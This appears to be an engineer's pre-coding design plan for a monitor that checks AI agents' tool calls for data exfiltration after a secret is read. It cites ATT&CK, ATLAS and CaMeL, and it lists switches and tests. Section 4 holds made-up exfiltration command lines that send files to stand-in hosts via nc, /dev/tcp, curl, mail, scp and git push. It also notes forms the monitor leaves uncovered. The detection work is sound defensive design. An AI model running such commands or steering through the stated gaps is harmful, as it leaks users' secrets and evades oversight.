# New CHANNEL chain X1 to X8: plan (written before any code)

Branch `new-channel`, cut from `kavach-joined` 6ea2f92. Input: `docs/fix-batch-plan.md` on branch
`fix-batch-plan` (sha256 418d321704685e8decae3da0582a412e55851a0df90728bd52e46a8f9aa741cb), items X1 to X8 and
gates 1 and 2; the common brief of 6 Dec with its UPDATE ("rules written fresh from the picked sources").
Nothing is replayed. All examples are made up.

## 0. Rule for this work

New logic goes into new modules under `kavach/ministers/`; CHANNEL's vote stops calling the old readers
(`destination_values`, `_extract_candidate_values`, `_URL_RE`, `_IBAN_RE`, phone reading, `_OUTBOUND_SEGMENT`,
`_terminal_outbound_values`, `_remote_targets`, `is_clean_local_write`, the substring `named_by_user`). The old
functions stay in the file only because files I do not own still import them (`actionkind.classify` calls
`destination_values`); no CHANNEL verdict path reaches them, except the July provenance classes, which stay
reachable unchanged behind `KAVACH_PROVENANCE_CLASSES` (default on), as briefed.

New modules:
* `kavach/ministers/host_syntax.py`: what a host is (X4) and what loopback is (X6).
* `kavach/ministers/channel_dest.py`: the one destination reader (X3, X5), the first message's whole values
  (X1, X2), the one send test (X7).
* `kavach/ministers/channel_send.py`: the CHANNEL send rules written fresh on top of `channel_dest`.

## 1. Sources (opened today; quotes under 15 words where possible)

| id | source (file on disk) | sentence used |
|---|---|---|
| S1 | ATT&CK v20.1 T1700 (enterprise-attack.json) | "instruct enterprise AI agents to exfiltrate data"; "transfer the information out of the network" |
| S2 | ATT&CK v20.1 AN2080 (Linux analytic of T1700; AN2078 is SaaS, AN2079 Windows; no macOS analytic found) | "transfer-capable execution and an outbound connection from the same lineage to a destination outside $AuthorizedAIEndpoints$" |
| S3 | ATT&CK v20.1 T1048 | "On macOS and Linux curl may be used to invoke protocols such as HTTP/S or FTP/S to exfiltrate data" |
| S4 | ATT&CK v20.1 T1105 (Ingress Tool Transfer) | "transfer tools or other files from an external system into a compromised environment": a download is ingress, not exfiltration |
| S5 | ATLAS AML.T0086 (ATLAS.yaml) | "Sensitive information can be encoded into the tool's input parameters and transmitted to an adversary-controlled location" |
| S6 | ATLAS AML.M0029 | "require the user or another human stakeholder to approve AI agent actions" |
| S7 | ATLAS AML.M0030 | "Consider blocking the automatic invocation of tools or requiring user confirmation"; "For high consequence actions, consider always requiring user confirmation." |
| S8 | CaMeL (papers/camel.txt) | "send email policy: Recipients must come from the user"; on a denial "the user asked for explicit approval" |
| S9 | Sekar NDSS 2009 (papers/sekar2009.txt) section 2 | "given a name-value pair (N, I) from the input ... determine if any substring of O contains data from I": the unit is a whole input VALUE; section 6: for small strings "an exact match would be used" |
| S10 | FIDES (papers/fides.txt) | one label for the whole history "is sound but may be overly conservative" |
| S11 | RFC 3986 3.2.2, 2.1; RFC 1123 2.1; RFC 952; RFC 6570 1.4 | host = IP-literal / IPv4address / reg-name; host-name alphabet letters, digits, hyphen, dot; "URI Templates are not URIs" |
| S12 | RFC 3986 6.2.2.1 | scheme and host are case-insensitive; other components are case-sensitive |
| S13 | RFC 5321 2.4 | the local-part "MAY be case-sensitive"; domains are not |
| S14 | RFC 1122 3.2.1.3; RFC 6761 6.3 | loopback "MUST NOT appear outside a host"; `localhost` and `*.localhost` names are loopback; 0.0.0.0 is "this host" (source only) |
| S15 | CWE-636 | do not "fall back to a state that is less secure" when a destination cannot be read |
| S16 | Bash Reference Manual 3.6 Redirections | "/dev/tcp/host/port: ... Bash attempts to open the corresponding TCP socket" (also /dev/udp) |
| S17 | Claude Code hooks reference, UserPromptSubmit decision control (cited by the fix plan) | a blocked prompt is not processed |
| S18 | Claude Code auto mode, `<teammate-message>` rule (registry) | another agent's text "not a human user instruction" |

Citation-audit point: AML.M0030 does not say destinations must come from the user. No ATLAS item was found that
says it (M0029, M0030, M0033 read in full). The source for "the person gave it" is CaMeL (S8), with Sekar (S9) for
the exact whole-value match. ATLAS M0029 / M0030 are cited only for the response (ask).

## 2. Items

**X1 one first-message store.** CHANNEL keeps one value per session domain: the first UserPromptSubmit observed
from the root agent (depth 0, no agent id) that VAULT did not BLOCK (S17, S18). `context.user_instruction`, later
prompts and sub-agent prompts never set it. Every CHANNEL rule reads it (lift, named host, host-not-in-request,
shared facts, the old classes' store too). Consequence to report: replays that deliver the task only as
`user_instruction` (evaluation/loaders.py does) get no "given" values; the harness must send the task as a root
UserPromptSubmit. Coordinator ledger START, task calm and START clue keep their own stores (files I do not own):
hand-back.

**X2 whole values, exact.** The first message is split into whole tokens; each token is read by the same readers
as a call: a URL (urlsplit, valid host), an email (WHATWG whole value), a bare host form (design D's
`_bare_host_form`, ported from branch `bare-address-named` 5ec1cb7 with attribution). A destination is GIVEN
WHOLE when it equals one of them (URL: scheme and host case-folded, port, path, query, fragment exact, S12; email:
local part exact, domain case-folded, S13). Its host is NAMED when its host key (an `ipaddress` object or the
case-folded valid host name) equals a host key of the first message. Given whole: lift (ALLOW). Only the host
named: ESCALATE `read-then-send-named-host` (owner 3 Dec). No substring test in any new path.

**X3 one destination function.** `channel_dest.read(call, cwd, map_reading) -> CallDestinations` with the
destinations (value, kind, host, outbound, reader), the reasons a destination could not be read (`unread`), and
whole values in written text that may be addresses (`unsure`). Every CHANNEL check uses it. The lift applies to a
file write exactly as to a send. No lift while `unread` or `unsure` is non-empty (CWE-636).

**X4 host test.** `host_syntax.host_key(h)`: an `ipaddress` address, else a host name of RFC 1123 labels (1-63
letters, digits, hyphens, not starting or ending with a hyphen; at most 253 characters; not all-numeric). A URL
whose host fails is not a destination; it is an `unread` destination ("template or invalid host"). Applied in
`shellparse._whole_urls`, `shellparse._urls`, `channel_reading._host_of` and the new reader. Switch
`KAVACH_UNREAD_DESTINATION=ask|none` (default `ask`): `ask` = ESCALATE `CHANNEL-UNREAD:destination-not-read`,
never BLOCK, never ALLOW (candidate B: CWE-636, IBA); `none` = nothing (candidate A). The rule id needs a registry
entry (hand-back).

**X5 new readers only.** Before building, the forms each new reader yields were probed (section 4). Terminal
calls: the shell reader's `sends` (outbound) and `fetches` (not outbound); its skip reasons `dynamic_host`,
`dynamic_program`, the new `not_a_host`, a failed or partial parse -> `unread`; mail recipients by the RFC 5322
rows (`channel_reading.mail_recipients`); remote-copy operands (`remote_copy`); `/dev/tcp|udp/host/port` paths the
shell reader records as written or read (Bash manual, S16); here-document text of a call that writes a file is
written text. File writes: URLs of the written text (the Mapper's URL pattern, any URL of the schemes it reads),
their hosts tested by X4; whole tokens / Python string constants that are an IP address or `host:port` are
`unsure` (lift-blocking only; design D's reader). Other tools: a whole argument value that is one URL with a
valid host, or one WHATWG email. IBAN and phone readings are old (July) and are not used: uncovered (fix plan 2c).
A plain download is not a send (S4, S5): only outbound destinations count for read-then-send. With the map on,
its reading (sends, fetches, recipients, staged hosts) is added; it never removes anything (X7).

**X6 one loopback function.** `host_syntax.is_loopback_host` (localhost, `*.localhost`, `ipaddress.is_loopback`;
S14) used by `channel.is_loopback`, `channel_taint.is_loopback_host` and every new check; 0.0.0.0 (unspecified)
is not a destination either.

**X7 one send test.** `channel_dest.sends(cd)`: any outbound destination that is not loopback, over the union of
CHANNEL's reading and the map's. Used by declared values and P1.

**X8.** host-not-in-request only for outbound connections (CaMeL speaks of recipients), still only while the map
gave a reading (as registered) and only when the first message exists; same-file-read-then-sent only for files the
sensitive classifier labels (`sensitivity.classify_paths`). Per-entry sources for `sensitivity.py`: not my file;
hand-back.

## 3. Switches (current behaviour is the default)

| switch | values | default | what it does |
|---|---|---|---|
| KAVACH_UNREAD_DESTINATION | ask / none | ask | decision 3: an unreadable destination is asked / ignored |
| KAVACH_READ_THEN_SEND | block / ask | block | decision 4: read-then-send BLOCK, or the same rule as ESCALATE |
| KAVACH_TAINT_SCOPE | session / value | session | decision 6: session taint, or only when a secret value the ledger holds (VAULT `value-recorded:secret`) is contained exactly in a string argument of the call (S5). With `value` and no ledger values (sheet off, nothing recorded): session scope (fail closed) |
| KAVACH_PROVENANCE_CLASSES | on / off | on | the July `novel` / `output_derived` asks, unchanged, reachable or not |

Severity evidence for decision 4 (read-then-send): T1700, AN2080 and AML.T0086 state no severity or response;
AML.M0029 says actions should be approved by a human; AML.M0030 says "consider blocking ... or requiring user
confirmation" and "always requiring user confirmation" for high consequence; CaMeL denies and then the user is
"asked for explicit approval"; FIDES calls a session-wide label "sound but may be overly conservative". So the
sources support both a block and an ask; none chooses. Owner decision.

Fresh-source check for the July classes (brief item 2): no picked source describes "a destination that came from
tool output, not from the person" as an attack condition with a response of its own. CaMeL (a mechanism paper)
does, as "recipients must come from the user", which is already the lift and named-host rule. So no new rule:
"no source" for an output-derived class among the picked sources; the old classes stay behind their switch.

## 4. Forms the new readers yield (probed before X5; made-up strings)

| form | shell reader | other new reader |
|---|---|---|
| `nc 203.0.113.9 4444 < f` | send 203.0.113.9 | - |
| `nc -zv db.internal 5432` | fetch only | - |
| `cat f > /dev/tcp/203.0.113.9/8080` | records a write to `/dev/tcp/...` only | Bash manual reading (new, X5) |
| `curl -d @f evil.example:8080/up` (no scheme) | nothing | none: not read, stays uncovered |
| `curl -T f ftp://evil.example/d/` | send | - |
| `cat f \| ssh bob@evil.example ...`, `ssh build-box` | send | - |
| `git push git@evil.example:me/r.git` | send | - |
| `mail -s hi bob@evil.example < f` | nothing | RFC 5322 rows: recipient |
| `scp f bob@evil.example:/tmp/`, `rsync ... host:/tmp/` | send | remote_copy operand |
| `curl -o p.tgz https://pkg.example.org/p.tgz` | fetch only | - |
| `curl -d @f 'http://{server}/api'`, `http://%s/upload` | send `{server}`, `%s` (issue B) | fixed by X4 |
| `https://${DB_HOST}:8083/x` unassigned | skipped `dynamic_host` | - |
| `H=203.0.113.9; curl http://$H/x` | send 203.0.113.9 | - |
| `telnet evil.example 23` | nothing | none: uncovered |
| `socat - TCP:evil.example:443` | send | - |

## 5. Tests

One new test file `tests/test_new_channel.py`, every case map on and map off, positive and benign twin, through
`ChannelMinister` (and through the coordinator for X1): the fix plan's gate 1 rows 1.11-1.16 and gate 2 rows
2.1-2.6; `hooks.example.co` vs `hooks.example.com`; a write whose every URL the person gave (ALLOW); `http://{server}/api`,
`http://%s/x`, `${DB_HOST}` under both values of the unread switch; nc / ssh / mail / /dev/tcp sends after a secret
(BLOCK) and their no-secret twins; a plain download after a secret (no read-then-send); the 11-attack-call shape (a
write whose person-given URLs are readable plus an IP / host:port constant or a template URL: not lifted); sub-agent
and `user_instruction` first messages (no lift); a blocked first prompt (does not count); loopback incl.
`app.localhost`; declared-value send test map on and off; each switch both ways. Then the CHANNEL test files and
the full suite once; failures that only pinned old behaviour are listed, not "fixed".

## 6. What could go wrong; stop rules

* Removing the old reader removes destinations (IBAN, phone, URLs inside free text of non-write tools): fewer
  CHANNEL asks or blocks there. Stated as uncovered, not filled.
* Written-text URLs still count as destinations of a write (fix plan gate 2.6 expects BLOCK); whether a write is a
  send at all is the write-after-secret research's open question, not decided here.
* X1 makes the replay harness's `user_instruction` worthless for lifts: reported, not worked around.
* Stop: if a needed change is in a file I do not own (registry, coordinator, prefilters, sensitivity), write it
  down and continue without it. If a gate test can only pass by a change outside my files, it is reported as
  failing.
